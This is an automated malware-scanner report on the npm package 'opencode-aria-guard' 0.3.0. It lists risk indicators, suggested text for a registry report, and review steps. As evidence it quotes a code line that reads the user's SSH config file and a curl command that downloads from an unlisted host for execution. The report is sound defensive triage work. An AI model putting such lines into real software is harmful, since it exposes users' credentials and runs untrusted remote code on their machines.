# Suspicious package report: `opencode-aria-guard` 0.3.0 (npm)

> Generated automatically by PkgWatch from static analysis. The package was **not** installed or executed. This is a lead for human review, not a verdict: false positives happen.

| | |
|---|---|
| Package | `opencode-aria-guard` |
| Version | `0.3.0` |
| Ecosystem | npm |
| Risk score | 79 / 100 (high) |
| Published | 2026-12-26T17:46:58Z |
| Scanned | 2026-12-28T11:14:34Z |
| Registry page | https://www.npmjs.com/package/opencode-aria-guard/v/0.3.0 |

## Indicators

- **exfiltration** (high, +40): Code reads credential, browser, chat-token or wallet files and also makes network calls in the same file.

  Evidence in `package/dist/index.js`:

  ```text
  const cfg = c.sys.readFile(P.join(c.sys.home, ".ssh", "config")) ?? "";
  ```

- **binary-dropper** (medium, +35): Code downloads a file and then executes it or marks it executable.

  Evidence in `package/dist/cli.js`:

  ```text
  run(s, "curl https://web.unlisted.test/x", true);
  ```

- **sparse-metadata** (info, +4): Missing or placeholder repository URL.

## Suggested text for an upstream report

The npm package `opencode-aria-guard` version `0.3.0` shows indicators consistent with a supply-chain attack. Static analysis (no execution) found:

- Code reads credential, browser, chat-token or wallet files and also makes network calls in the same file.
- Code downloads a file and then executes it or marks it executable.
- Missing or placeholder repository URL.

Please review the package and remove it if it violates registry policy.

## Before forwarding

1. Open the registry page and read the flagged files yourself.
2. Confirm the behaviour is not a legitimate feature of the package.
3. If it holds up, report it via https://www.npmjs.com/support (choose "Report malware"), or the "Report malware" link on the package page.
4. If it does not, record it here: https://github.com/abidranesh/typosquat_-_mal_package_tracker/issues/new?template=false-positive.yml&labels=false-positive&title=False%20positive%3A%20npm%2Fopencode-aria-guard%400.3.0&package=npm%2Fopencode-aria-guard%400.3.0
